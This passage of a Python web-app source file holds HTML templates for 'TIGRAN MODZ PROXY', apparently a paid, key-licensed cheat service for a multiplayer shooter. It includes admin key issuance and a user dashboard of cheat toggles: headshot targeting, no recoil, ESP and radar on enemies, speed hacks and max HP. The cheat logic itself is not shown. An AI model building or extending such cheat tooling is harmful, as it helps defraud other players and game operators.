<html lang="pt-BR"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TIGRAN MODZ · ADMIN</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.manifest{padding:52px 44px;display:flex;flex-direction:column;justify-content:space-between;border-right:1px solid var(--line)}
.form-panel{padding:52px 44px;display:flex;flex-direction:column;justify-content:center}
.login-shell{width:min(1000px,100%);display:grid;grid-template-columns:1.05fr .95fr;min-height:600px}
.mark{display:flex;align-items:center;gap:12px;font-weight:900;letter-spacing:3px;font-size:20px}
.mark i{display:grid;place-items:center;width:44px;height:44px;background:linear-gradient(135deg,var(--p1),var(--p3));color:#fff;border-radius:10px;box-shadow:0 0 20px var(--p1)}
.manifest h1{font-size:56px;line-height:.95;letter-spacing:-3px;margin:60px 0 0;max-width:420px}
.manifest p{color:var(--muted);line-height:1.75;max-width:380px;margin-top:16px}
.label{font:700 10px monospace;letter-spacing:3px;color:var(--p3);text-transform:uppercase}
.form-panel h2{font-size:32px;margin:12px 0 8px;letter-spacing:-1px}
.sub{color:var(--muted);margin-bottom:26px;font-size:14px}
.error{margin-top:14px;color:#ff8e8e;font:700 11px monospace}
.foot{margin-top:30px;color:#6b5a70;font:10px monospace}
@media(max-width:780px){.login-shell{grid-template-columns:1fr}.manifest{padding:32px 22px;min-height:240px}.manifest h1{font-size:38px}.form-panel{padding:32px 22px}}
</style></head><body>
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<div class="wrap"><main class="login-shell glass fade-in">
<section class="manifest"><div><div class="mark"><i class="fa-solid fa-bolt"></i> TIGRAN MODZ PROXY</div><div class="scan"></div><div style="margin-top:60px" class="label">PRIVATE CONTROL SYSTEM</div><h1>Enter the <span class="neon-text">operator</span> console.</h1><p>Admin area.</p></div><div style="font:11px monospace;color:#7a6578">NODE / 07 · AUTH REQUIRED</div></section>
<section class="form-panel"><div class="label">ADMIN AUTHENTICATION</div><h2>Login</h2><p class="sub">Enter credentials.</p>
<form method="POST"><div class="field"><label for="u">Username</label><input id="u" name="username" required></div><div class="field"><label for="p">Password</label><input id="p" type="password" name="password" required></div><button class="glow-btn" type="submit">Login <i class="fa-solid fa-arrow-right"></i></button>{% if error %}<div class="error">{{ error }}</div>{% endif %}</form>
<div class="foot"><i class="fa-solid fa-shield-halved"></i> PROTECTED SESSION</div></section>
</main></div>
<script>""" + NEON_JS + """</script></body></html>"""

KEY_PAGE = """<!doctype html>
<html lang="pt-BR"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TIGRAN MODZ · ACCESS</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.access{width:min(1000px,100%);display:grid;grid-template-columns:1.05fr .95fr;min-height:620px}
.visual{padding:48px;display:flex;flex-direction:column;justify-content:space-between}
.brand{font-weight:900;letter-spacing:3px;font-size:18px}
.brand b{color:var(--p1)}
.visual h1{font-size:60px;line-height:.9;letter-spacing:-4px;margin:20px 0 0;max-width:400px}
.visual p{color:var(--muted);line-height:1.7;max-width:340px;margin-top:16px;font-size:14px}
.info-strip{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-top:24px}
.info-card{background:rgba(10,5,20,.6);border:1px solid var(--line);border-radius:12px;padding:11px 12px;font:11px monospace}
.info-card small{display:block;color:var(--muted);font-size:9px;margin-bottom:5px}
.info-card b{color:var(--p3);font-size:13px}
.access-form{padding:48px 42px;display:flex;flex-direction:column;justify-content:center}
.access-form h2{font-size:30px;margin:12px 0 6px}
#keyError{color:#ff8e8e;margin-top:14px;font:700 11px monospace}
@media(max-width:780px){.access{grid-template-columns:1fr}.visual{padding:28px 20px}.visual h1{font-size:38px}.access-form{padding:28px 20px}}
</style></head><body>
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<div class="wrap"><main class="access glass fade-in">
<section class="visual"><div><div class="brand"><i class="fa-solid fa-key"></i> TIGRAN MODZ <b>PROXY</b></div><div class="scan"></div><div style="margin-top:40px" class="label">ACCESS GATE</div><h1>One key. <span class="neon-text">Full access.</span></h1><p>Use admin-issued key.</p></div>
<div class="info-strip">
<div class="info-card"><small>Country</small><b id="uCountry">—</b></div>
<div class="info-card"><small>City</small><b id="uCity">—</b></div>
<div class="info-card"><small>Time</small><b id="uTime">--:--:--</b></div>
<div class="info-card"><small>Weather</small><b id="uWeather">—</b></div>
</div></section>
<section class="access-form"><div class="label">USER ACCESS</div><h2>Validate</h2><p class="sub">Paste your key.</p>
<form id="keyForm"><div class="field"><label for="k">Access key</label><input id="k" required placeholder="TIGRAN-MDZ-PROXY-0000"></div><button class="glow-btn" type="submit">Open dashboard</button><div id="keyError"></div></form>
</section>
</main></div>
<script>""" + NEON_JS + """
fetch('/api/user/info').then(r=>r.json()).then(d=>{
  document.getElementById('uCountry').textContent=(d.country||'—')+(d.country_code?' ('+d.country_code+')':'');
  document.getElementById('uCity').textContent=d.city||'—';
  if(d.timezone){function tick(){try{document.getElementById('uTime').textContent=new Date().toLocaleTimeString('ru-RU',{timeZone:d.timezone,hour12:false})}catch(e){}}tick();setInterval(tick,1000)}
  if(d.weather){document.getElementById('uWeather').textContent=(d.weather.temp||'?')+'°C · '+(d.weather.desc||'')}
}).catch(()=>{});
document.getElementById('keyForm').addEventListener('submit',async e=>{
  e.preventDefault();const b=e.target.querySelector('button'),m=document.getElementById('keyError');
  b.disabled=true;m.textContent='VALIDATING...';
  try{
    const r=await fetch('/verify',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({key:document.getElementById('k').value.trim()})});
    const d=await r.json();if(!r.ok||!d.success)throw Error(d.message||'INVALID KEY');
    playSuccess();m.style.color='#22d3ee';m.textContent='✓ ACCESS GRANTED';
    setTimeout(()=>location.href='/dashboard',700);
  }catch(err){m.style.color='#ff8e8e';m.textContent=err.message;playError();b.disabled=false}
});
</script></body></html>"""

ADMIN_DASHBOARD = """<!doctype html>
<html lang="pt-BR"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TIGRAN MODZ · ADMIN</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.admin{min-height:100vh;display:grid;grid-template-columns:240px 1fr;position:relative;z-index:2}
.nav{padding:26px 18px;background:rgba(10,5,20,.7);border-right:1px solid var(--line);display:flex;flex-direction:column}
.brand{font-weight:900;letter-spacing:2px;font-size:15px}
.brand span{color:var(--p1)}
.nav-links{margin-top:40px;display:grid;gap:6px}
.nav-links a{padding:12px 14px;color:var(--muted);text-decoration:none;font:700 10px monospace;text-transform:uppercase;border-radius:12px;cursor:none}
.nav-links a:hover,.nav-links a.active{background:linear-gradient(90deg,rgba(255,45,149,.15),transparent);border:1px solid rgba(255,45,149,.35);color:#fff}
.logout{display:block;margin-top:auto;padding:12px 14px;color:#ff9a9a;text-decoration:none;font:700 10px monospace;border-radius:12px;border:1px solid rgba(255,100,100,.25);text-align:center;cursor:none}
.workspace{padding:32px 40px;max-width:1300px;width:100%}
.bar{display:flex;justify-content:space-between;border-bottom:1px solid var(--line);padding-bottom:26px;flex-wrap:wrap;gap:14px}
.bar h1{font-size:38px;margin:8px 0 0}
.eyebrow{font:700 10px monospace;color:var(--p3)}
.profile{font:11px monospace;padding:8px 14px;border-radius:999px;background:rgba(34,211,238,.1);border:1px solid rgba(34,211,238,.3)}
.cards{display:grid;grid-template-columns:1.2fr .8fr;gap:16px;margin-top:24px}
.card{background:rgba(20,10,30,.55);border:1px solid var(--line);border-radius:18px;padding:22px}
.card h2{font-size:13px;letter-spacing:1px;text-transform:uppercase;color:var(--p3)}
.field label{display:block;color:var(--muted);font:700 10px monospace;margin-bottom:7px}
.field input{width:100%;padding:12px 14px;border-radius:10px;border:1px solid var(--line);background:rgba(5,3,10,.7);color:#fff;outline:none}
.stats{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.stat{padding:18px;background:rgba(10,5,20,.6);border:1px solid var(--line);border-radius:14px}
.stat small{display:block;color:var(--muted);font:700 9px monospace}
.stat strong{display:block;font-size:34px;margin-top:10px;background:linear-gradient(135deg,var(--p1),var(--p3));-webkit-background-clip:text;background-clip:text;color:transparent}
.wide{margin-top:16px}
table{width:100%;border-collapse:collapse;font-size:12px}
th,td{text-align:left;padding:13px 10px;border-bottom:1px solid var(--line)}
th{color:var(--muted);font:700 9px monospace;text-transform:uppercase}
td{color:#d8c9e0}
.badge{padding:5px 9px;border-radius:8px;background:rgba(255,45,149,.12);border:1px solid rgba(255,45,149,.35);color:#ff7ec0;font:700 10px monospace}
.danger{background:rgba(255,80,80,.15);border:1px solid rgba(255,80,80,.4);color:#ffaaaa;font:800 10px monospace;padding:8px 12px;border-radius:8px;cursor:none}
.generated{margin-top:14px;padding:12px;border-radius:10px;background:rgba(34,211,238,.08);border:1px solid rgba(34,211,238,.3);color:#8ff0ff;font:800 15px monospace}
@media(max-width:820px){.admin{grid-template-columns:1fr}.workspace{padding:20px 14px}.cards{grid-template-columns:1fr}}
</style></head><body data-ai="1">
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<main class="admin">
<aside class="nav">
<div class="brand"><i class="fa-solid fa-bolt"></i> TIGRAN MODZ <span>PROXY</span></div>
<div class="nav-links"><a class="active" href="/admin/dashboard">Overview</a><a href="#keys">Keys</a><a href="#ips">Sessions</a></div>
<a class="logout" href="/admin/logout">Logout</a>
</aside>
<section class="workspace">
<header class="bar fade-in"><div><div class="eyebrow">ADMIN CONTROL</div><h1 class="neon-text">Operations</h1></div><div class="profile">● ONLINE</div></header>
<div class="cards fade-in">
<section class="card"><h2>New key</h2>
<div class="field"><label>Prefix</label><input id="keyPrefix" value="TIGRAN-MDZ-PROXY"></div>
<div class="field"><label>IP limit</label><input id="ipLimit" type="number" value="1" min="1"></div>
<div class="field"><label>Days</label><input id="keyDays" type="number" value="7" min="1"></div>
<button class="glow-btn" style="width:100%" onclick="generateKey()">Generate</button>
<div id="generatedKey" class="generated" style="display:none"></div>
</section>
<section class="card"><h2>Summary</h2>
<div class="stats"><div class="stat"><small>TOTAL KEYS</small><strong>{{ keys|length }}</strong></div><div class="stat"><small>ACTIVE IPS</small><strong>{{ ips|length }}</strong></div></div>
</section></div>
<section class="card wide fade-in"><h2>Keys</h2><table><thead><tr><th>KEY</th><th>LIMIT</th><th>USES</th><th>DAYS</th><th>ACTION</th></tr></thead><tbody>{% for key, data in keys.items() %}<tr><td><span class="badge">{{ key }}</span></td><td>{{ data.limit }}</td><td>{{ data.used_ips|length }}</td><td>{{ data.days }}</td><td><button class="danger" onclick="revokeKey('{{ key }}')">REVOKE</button></td></tr>{% else %}<tr><td colspan="5">No keys.</td></tr>{% endfor %}</tbody></table></section>
<section class="card wide fade-in"><h2>Sessions</h2><table><thead><tr><th>IP</th><th>KEY</th><th>EXPIRES</th><th>STATUS</th></tr></thead><tbody>{% for ip, key in ips.items() %}<tr><td>{{ ip }}</td><td><span class="badge">{{ key }}</span></td><td>{% if key_expiry[ip] %}{{ key_expiry[ip].strftime('%d/%m/%Y') }}{% else %}-{% endif %}</td><td>● ACTIVE</td></tr>{% else %}<tr><td colspan="4">No sessions.</td></tr>{% endfor %}</tbody></table></section>
</section></main>
<script>""" + NEON_JS + """
async function generateKey(){const o=document.getElementById('generatedKey');o.style.display='block';o.textContent='...';try{const r=await fetch('/admin/generate',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({prefix:document.getElementById('keyPrefix').value.trim()||'TIGRAN-MDZ-PROXY',limit:Math.max(1,parseInt(document.getElementById('ipLimit').value)||1),days:Math.max(1,parseInt(document.getElementById('keyDays').value)||7)})});const d=await r.json();if(!r.ok||!d.key)throw Error(d.error||'Err');o.textContent='✓ '+d.key;playSuccess();setTimeout(()=>location.reload(),1400)}catch(e){o.textContent='ERROR: '+e.message;playError()}}
async function revokeKey(key){if(!confirm('Revoke '+key+'?'))return;const r=await fetch('/admin/revoke',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({key})});const d=await r.json();if(d.success){playSuccess();location.reload()}else{alert(d.error||'Err');playError()}}
</script></body></html>"""

DASHBOARD_PAGE = """<!doctype html>
<html lang="pt-BR"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TIGRAN MODZ · DASHBOARD</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.app{min-height:100vh;display:grid;grid-template-columns:240px 1fr;position:relative;z-index:2}
.side{padding:26px 18px;background:rgba(10,5,20,.7);border-right:1px solid var(--line);display:flex;flex-direction:column}
.brand{font-weight:900;letter-spacing:2px;font-size:15px}
.brand span{color:var(--p1)}
.side nav{margin-top:40px;display:grid;gap:6px}
.side nav div{padding:12px 14px;color:var(--muted);font:700 10px monospace;text-transform:uppercase;border-radius:12px;cursor:none}
.side nav div.active{background:linear-gradient(90deg,rgba(255,45,149,.18),transparent);border:1px solid rgba(255,45,149,.4);color:#fff}
.side-foot{margin-top:auto;color:#6b5a70;font:10px monospace}
.main{padding:32px 40px;max-width:1250px;width:100%}
.top{display:flex;justify-content:space-between;padding-bottom:26px;border-bottom:1px solid var(--line);flex-wrap:wrap;gap:14px}
.top h1{margin:8px 0 0;font-size:36px}
.eyebrow{font:700 10px monospace;color:var(--p3)}
.status{display:flex;gap:8px;align-items:center;color:#ff7ec0;font:700 10px monospace;padding:8px 14px;border-radius:999px;background:rgba(255,45,149,.1);border:1px solid rgba(255,45,149,.3)}
.dot{width:8px;height:8px;background:var(--p1);border-radius:50%}
.info-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:12px;margin:26px 0}
.info-card{background:rgba(20,10,30,.6);border:1px solid var(--line);border-radius:14px;padding:14px}
.info-card i{color:var(--p3);font-size:14px}
.info-card small{display:block;color:var(--muted);font:700 9px monospace;text-transform:uppercase;margin:6px 0 4px}
.info-card b{color:#fff;font-size:15px;font-weight:800;display:block}
.ip{margin:6px 0 22px;display:flex;align-items:center;gap:12px;padding:14px 18px;background:rgba(20,10,30,.6);border:1px solid var(--line);border-radius:14px;font:12px monospace;color:#c8b9d0;flex-wrap:wrap}
.tag{padding:5px 10px;border-radius:8px;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff;font:800 9px monospace}
.preset-bar{display:flex;gap:8px;flex-wrap:wrap;margin:0 0 20px}
.preset-bar button{padding:10px 16px;border-radius:10px;border:1px solid var(--line);background:rgba(20,10,30,.7);color:#c8b9d0;font:700 10px monospace;cursor:none;transition:.2s}
.preset-bar button:hover{border-color:var(--p1);color:#fff}
.preset-bar .primary{background:linear-gradient(135deg,var(--p1),var(--p3));color:#fff;border:0}
.preset-bar .danger{background:rgba(255,80,80,.15);border-color:rgba(255,80,80,.4);color:#ffaaaa}
.section-title{display:flex;align-items:center;gap:10px;margin:26px 0 12px;font:800 11px monospace;color:#c8b9d0;text-transform:uppercase}
.controls{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:12px}
.control{display:flex;align-items:center;gap:14px;background:rgba(20,10,30,.55);border:1px solid var(--line);border-radius:16px;padding:16px;cursor:none;transition:.2s}
.control:hover{border-color:rgba(255,45,149,.5);transform:translateX(3px)}
.icon{width:36px;height:36px;display:grid;place-items:center;background:rgba(255,45,149,.15);border-radius:10px;color:var(--p1);font-size:14px;flex-shrink:0}
.info{flex:1;min-width:0}
.name{font-size:12px;font-weight:800}
.desc{color:var(--muted);font:10px monospace;margin-top:4px}
.sw{width:36px;height:20px;border-radius:20px;background:#322a38;padding:2px;transition:.25s;flex-shrink:0}
.sw .th{width:16px;height:16px;border-radius:50%;background:#8a7a90;transition:.25s}
.sw.on{background:linear-gradient(135deg,var(--p1),var(--p3))}
.sw.on .th{margin-left:16px;background:#fff}
#toast{position:fixed;bottom:24px;left:50%;transform:translateX(-50%) translateY(80px);padding:13px 22px;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff;font:800 11px monospace;border-radius:12px;opacity:0;transition:.3s;z-index:9999}
#toast.show{opacity:1;transform:translateX(-50%) translateY(0)}
@media(max-width:820px){.app{grid-template-columns:1fr}.main{padding:20px 14px}.controls{grid-template-columns:1fr}}
</style></head><body data-ai="1">
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<main class="app">
<aside class="side">
<div class="brand"><i class="fa-solid fa-bolt"></i> TIGRAN MODZ <span>PROXY</span></div>
<nav>
  <div class="active">Overview</div>
  <div onclick="location.href='/ai'">Tigran AI</div>
  <div onclick="location.href='/tools'">Tools</div>
</nav>
<div class="side-foot">SESSION ACTIVE</div>
</aside>
<section class="main">
<header class="top fade-in"><div><div class="eyebrow">USER CONSOLE</div><h1 class="neon-text">Dashboard</h1></div><div class="status"><i class="dot"></i> ONLINE</div></header>
<div class="info-grid">
<div class="info-card"><i class="fa-solid fa-globe"></i><small>Country</small><b id="uCountry">—</b></div>
<div class="info-card"><i class="fa-solid fa-location-dot"></i><small>City</small><b id="uCity">—</b></div>
<div class="info-card"><i class="fa-solid fa-clock"></i><small>Time</small><b id="uTime">--:--:--</b></div>
<div class="info-card"><i class="fa-solid fa-calendar"></i><small>Date</small><b id="uDate">—</b></div>
<div class="info-card"><i class="fa-solid fa-cloud-sun"></i><small>Weather</small><b id="uWeather">—</b></div>
<div class="info-card"><i class="fa-solid fa-moon"></i><small>Period</small><b id="uDayNight">—</b></div>
<div class="info-card"><i class="fa-solid fa-mobile-screen"></i><small>Device</small><b id="uDevice">—</b></div>
<div class="info-card"><i class="fa-solid fa-battery-three-quarters"></i><small>Battery</small><b id="uBattery">—</b></div>
</div>
<div class="ip"><span id="ipDisplay">LOADING...</span><b class="tag">AUTHORIZED</b><b class="tag" style="background:linear-gradient(135deg,var(--p3),var(--p2))" id="keyDisplay">—</b></div>

<div class="preset-bar">
<button class="primary" onclick="comboOn()">🚀 KILLER COMBO (ВКЛ ВСЁ)</button>
<button class="danger" onclick="comboOff()">⛔ ВЫКЛ ВСЁ</button>
<button onclick="savePreset()">💾 Сохранить пресет</button>
<button onclick="loadPreset()">📂 Загрузить</button>
<button onclick="loadPresetList()">📋 Список</button>
</div>

<div class="section-title">🎯 AIM & DAMAGE</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('hs_neck')"><div class="icon"><i class="fa-solid fa-crosshairs"></i></div><div class="info"><div class="name">HS PESCOÇO</div><div class="desc">PRECISION TARGET</div></div><div class="sw" id="sw_hs_neck"><div class="th"></div></div></div>
<div class="control" onclick="toggle('hs_chest')"><div class="icon"><i class="fa-solid fa-bullseye"></i></div><div class="info"><div class="name">HS PEITO</div><div class="desc">PRECISION TARGET</div></div><div class="sw" id="sw_hs_chest"><div class="th"></div></div></div>
<div class="control" onclick="toggle('aim_pro')"><div class="icon"><i class="fa-solid fa-crosshairs"></i></div><div class="info"><div class="name">AIM PRO</div><div class="desc">MAX SENSITIVITY</div></div><div class="sw" id="sw_aim_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('headshot_pro')"><div class="icon"><i class="fa-solid fa-skull"></i></div><div class="info"><div class="name">HEADSHOT PRO</div><div class="desc">HEAD DAMAGE BOOST</div></div><div class="sw" id="sw_headshot_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('no_recoil_pro')"><div class="icon"><i class="fa-solid fa-wind"></i></div><div class="info"><div class="name">NO RECOIL</div><div class="desc">ZERO OTДAЧA</div></div><div class="sw" id="sw_no_recoil_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('ballistic_pro')"><div class="icon"><i class="fa-solid fa-rocket"></i></div><div class="info"><div class="name">BALLISTIC PRO</div><div class="desc">TRACE + LIMITS</div></div><div class="sw" id="sw_ballistic_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('high_sensi')"><div class="icon"><i class="fa-solid fa-sliders"></i></div><div class="info"><div class="name">SENSI ALTA</div><div class="desc">CONTROL PROFILE</div></div><div class="sw" id="sw_high_sensi"><div class="th"></div></div></div>
</div>

<div class="section-title">⚡ MOVEMENT</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('speed_run')"><div class="icon"><i class="fa-solid fa-person-running"></i></div><div class="info"><div class="name">SPEED RUN</div><div class="desc">MAX RUN/PRONE/SWIM</div></div><div class="sw" id="sw_speed_run"><div class="th"></div></div></div>
<div class="control" onclick="toggle('high_jump')"><div class="icon"><i class="fa-solid fa-arrow-up-from-bracket"></i></div><div class="info"><div class="name">HIGH JUMP</div><div class="desc">x3 JUMP HEIGHT</div></div><div class="sw" id="sw_high_jump"><div class="th"></div></div></div>
<div class="control" onclick="toggle('sprint_combo')"><div class="icon"><i class="fa-solid fa-bolt"></i></div><div class="info"><div class="name">SPRINT COMBO</div><div class="desc">SAFE SPEED PACK</div></div><div class="sw" id="sw_sprint_combo"><div class="th"></div></div></div>
<div class="control" onclick="toggle('swim_pro')"><div class="icon"><i class="fa-solid fa-water"></i></div><div class="info"><div class="name">SWIM PRO</div><div class="desc">FAST SWIM</div></div><div class="sw" id="sw_swim_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('fly_glide_pro')"><div class="icon"><i class="fa-solid fa-dove"></i></div><div class="info"><div class="name">FLY GLIDE</div><div class="desc">GLIDE/FOLD WING</div></div><div class="sw" id="sw_fly_glide_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('backjump_v1')"><div class="icon"><i class="fa-solid fa-arrow-up"></i></div><div class="info"><div class="name">BACKJUMP</div><div class="desc">MOVEMENT MODULE</div></div><div class="sw" id="sw_backjump_v1"><div class="th"></div></div></div>
<div class="control" onclick="toggle('zig_zag_move')"><div class="icon"><i class="fa-solid fa-arrows-left-right"></i></div><div class="info"><div class="name">ZIG ZAG</div><div class="desc">MOVEMENT MODULE</div></div><div class="sw" id="sw_zig_zag_move"><div class="th"></div></div></div>
<div class="control" onclick="toggle('vehicle_pro_v3')"><div class="icon"><i class="fa-solid fa-car"></i></div><div class="info"><div class="name">VEHICLE PRO</div><div class="desc">CAR GOD MODE</div></div><div class="sw" id="sw_vehicle_pro_v3"><div class="th"></div></div></div>
</div>

<div class="section-title">💪 HP & LOOT</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('hp_ap_max')"><div class="icon"><i class="fa-solid fa-heart"></i></div><div class="info"><div class="name">HP + AP MAX</div><div class="desc">MAX HP + ARMOR</div></div><div class="sw" id="sw_hp_ap_max"><div class="th"></div></div></div>
<div class="control" onclick="toggle('loot_master')"><div class="icon"><i class="fa-solid fa-box-open"></i></div><div class="info"><div class="name">LOOT MASTER</div><div class="desc">AUTO PICKUP + BIG BAG</div></div><div class="sw" id="sw_loot_master"><div class="th"></div></div></div>
<div class="control" onclick="toggle('loot_mega')"><div class="icon"><i class="fa-solid fa-truck-fast"></i></div><div class="info"><div class="name">LOOT MEGA</div><div class="desc">INSTANT PICKUP 30+</div></div><div class="sw" id="sw_loot_mega"><div class="th"></div></div></div>
<div class="control" onclick="toggle('instant_use')"><div class="icon"><i class="fa-solid fa-stopwatch"></i></div><div class="info"><div class="name">INSTANT USE</div><div class="desc">0s USE TIME</div></div><div class="sw" id="sw_instant_use"><div class="th"></div></div></div>
</div>

<div class="section-title">👁 ESP & RADAR</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('esp_radar')"><div class="icon"><i class="fa-solid fa-eye"></i></div><div class="info"><div class="name">ESP + RADAR</div><div class="desc">ENEMY STEPS/FIRE/HP</div></div><div class="sw" id="sw_esp_radar"><div class="th"></div></div></div>
<div class="control" onclick="toggle('mega_radar')"><div class="icon"><i class="fa-solid fa-satellite-dish"></i></div><div class="info"><div class="name">MEGA RADAR</div><div class="desc">WHOLE MAP UAV</div></div><div class="sw" id="sw_mega_radar"><div class="th"></div></div></div>
<div class="control" onclick="toggle('hint_master')"><div class="icon"><i class="fa-solid fa-bell"></i></div><div class="info"><div class="name">HINT MASTER</div><div class="desc">ALL HINTS ON</div></div><div class="sw" id="sw_hint_master"><div class="th"></div></div></div>
<div class="control" onclick="toggle('loud_enemy')"><div class="icon"><i class="fa-solid fa-volume-high"></i></div><div class="info"><div class="name">LOUD ENEMY</div><div class="desc">HEAR ENEMY FAR</div></div><div class="sw" id="sw_loud_enemy"><div class="th"></div></div></div>
</div>

<div class="section-title">☀ VISION & VISUAL</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('full_bright_pro')"><div class="icon"><i class="fa-solid fa-sun"></i></div><div class="info"><div class="name">FULL BRIGHT</div><div class="desc">BRIGHT + NO FX</div></div><div class="sw" id="sw_full_bright_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('wide_fov')"><div class="icon"><i class="fa-solid fa-expand"></i></div><div class="info"><div class="name">WIDE FOV</div><div class="desc">FOV 120</div></div><div class="sw" id="sw_wide_fov"><div class="th"></div></div></div>
<div class="control" onclick="toggle('no_camera_shake')"><div class="icon"><i class="fa-solid fa-video"></i></div><div class="info"><div class="name">NO CAM SHAKE</div><div class="desc">STABLE CAMERA</div></div><div class="sw" id="sw_no_camera_shake"><div class="th"></div></div></div>
<div class="control" onclick="toggle('hud_names_pro')"><div class="icon"><i class="fa-solid fa-tag"></i></div><div class="info"><div class="name">HUD NAMES PRO</div><div class="desc">BIG NAME PLATES</div></div><div class="sw" id="sw_hud_names_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('quiet_self')"><div class="icon"><i class="fa-solid fa-volume-xmark"></i></div><div class="info"><div class="name">QUIET SELF</div><div class="desc">OWN VOLUME 0</div></div><div class="sw" id="sw_quiet_self"><div class="th"></div></div></div>
<div class="control" onclick="toggle('anim_speed_pro')"><div class="icon"><i class="fa-solid fa-person-walking"></i></div><div class="info"><div class="name">ANIM SPEED PRO</div><div class="desc">FAST ANIMATIONS</div></div><div class="sw" id="sw_anim_speed_pro"><div class="th"></div></div></div>
</div>

<div class="section-title">🎭 EMOTE & AUDIO</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('emote_master')"><div class="icon"><i class="fa-solid fa-masks-theater"></i></div><div class="info"><div class="name">EMOTE MASTER</div><div class="desc">ЛИМИТ ЭМОЦИЙ 99+</div></div><div class="sw" id="sw_emote_master"><div class="th"></div></div></div>
<div class="control" onclick="toggle('silent_self')"><div class="icon"><i class="fa-solid fa-volume-xmark"></i></div><div class="info"><div class="name">SILENT SELF</div><div class="desc">СВОИ ЗВУКИ 0</div></div><div class="sw" id="sw_silent_self"><div class="th"></div></div></div>
<div class="control" onclick="toggle('aware_enemy')"><div class="icon"><i class="fa-solid fa-ear-listen"></i></div><div class="info"><div class="name">AWARE ENEMY</div><div class="desc">СЛЫШНО ВРАГОВ ДАЛЕКО</div></div><div class="sw" id="sw_aware_enemy"><div class="th"></div></div></div>
<div class="control" onclick="toggle('ui_audio_pro')"><div class="icon"><i class="fa-solid fa-comment-dots"></i></div><div class="info"><div class="name">UI AUDIO PRO</div><div class="desc">ДОЛГИЕ СООБЩЕНИЯ</div></div><div class="sw" id="sw_ui_audio_pro"><div class="th"></div></div></div>
</div>

<div class="section-title">📡 RADAR & UAV</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('uav_super')"><div class="icon"><i class="fa-solid fa-satellite-dish"></i></div><div class="info"><div class="name">UAV SUPER</div><div class="desc">99999 ДАЛЬНОСТЬ</div></div><div class="sw" id="sw_uav_super"><div class="th"></div></div></div>
<div class="control" onclick="toggle('map_marker_pro')"><div class="icon"><i class="fa-solid fa-map-location-dot"></i></div><div class="info"><div class="name">MAP MARKER PRO</div><div class="desc">МГНОВЕННЫЕ МЕТКИ</div></div><div class="sw" id="sw_map_marker_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('multi_ping_pro')"><div class="icon"><i class="fa-solid fa-signal"></i></div><div class="info"><div class="name">MULTI PING PRO</div><div class="desc">ПИНГ 99 СЕРВЕРОВ</div></div><div class="sw" id="sw_multi_ping_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('spectator_pro')"><div class="icon"><i class="fa-solid fa-video"></i></div><div class="info"><div class="name">SPECTATOR PRO</div><div class="desc">КАМЕРА x20</div></div><div class="sw" id="sw_spectator_pro"><div class="th"></div></div></div>
</div>

<div class="section-title">⚡ MOVEMENT EXTRA</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('jumppad_god')"><div class="icon"><i class="fa-solid fa-arrow-up-from-bracket"></i></div><div class="info"><div class="name">JUMPPAD GOD</div><div class="desc">999 СКОРОСТЬ</div></div><div class="sw" id="sw_jumppad_god"><div class="th"></div></div></div>
<div class="control" onclick="toggle('glider_pro')"><div class="icon"><i class="fa-solid fa-parachute-box"></i></div><div class="info"><div class="name">GLIDER PRO</div><div class="desc">ПАРАШЮТ x99</div></div><div class="sw" id="sw_glider_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('movement_master_pro')"><div class="icon"><i class="fa-solid fa-person-skating"></i></div><div class="info"><div class="name">MOVEMENT MASTER</div><div class="desc">+300% СКОРОСТЬ</div></div><div class="sw" id="sw_movement_master_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('gameplay_extra')"><div class="icon"><i class="fa-solid fa-gamepad"></i></div><div class="info"><div class="name">GAMEPLAY EXTRA</div><div class="desc">HP/AP/РЮКЗАК МАКС</div></div><div class="sw" id="sw_gameplay_extra"><div class="th"></div></div></div>
</div>

<div class="section-title">🎯 HIT & AIM</div>
<div class="controls fade-in">
